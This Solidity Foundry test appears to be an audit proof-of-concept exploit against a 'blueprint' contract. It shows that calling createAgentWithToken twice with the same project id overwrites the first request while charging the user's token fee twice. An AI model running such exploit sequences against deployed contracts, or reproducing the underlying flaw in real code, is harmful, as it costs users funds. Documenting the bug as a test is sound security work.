// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_205_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address user = address(0xBEEF);
        _victim(user);
        _attacker(user);
        _protocol(address(blueprint));

        _configurePayment();

        mockToken.mint(user, 1_000e18);
        vm.prank(user);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pid = keccak256("L06-same-project");
        string memory url = "https://app.crestal.network";
        string memory p1 = "proposal-one";
        string memory p2 = "proposal-two";

        vm.startPrank(user);
        (bool ok1,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                p1,
                address(0),
                url,
                address(mockToken)
            )
        );
        assertTrue(ok1, "first createAgentWithToken failed");

        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                pid,
                p2,
                address(0),
                url,
                address(mockToken)
            )
        );
        vm.stopPrank();

        // Harmful outcome: the second request must succeed and overwrite/lose the first.
        assertTrue(ok2, "second createAgentWithToken reverted; no overwrite/lost request");
        assertEq(mockToken.balanceOf(user), 800e18, "user should have paid twice");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }
}
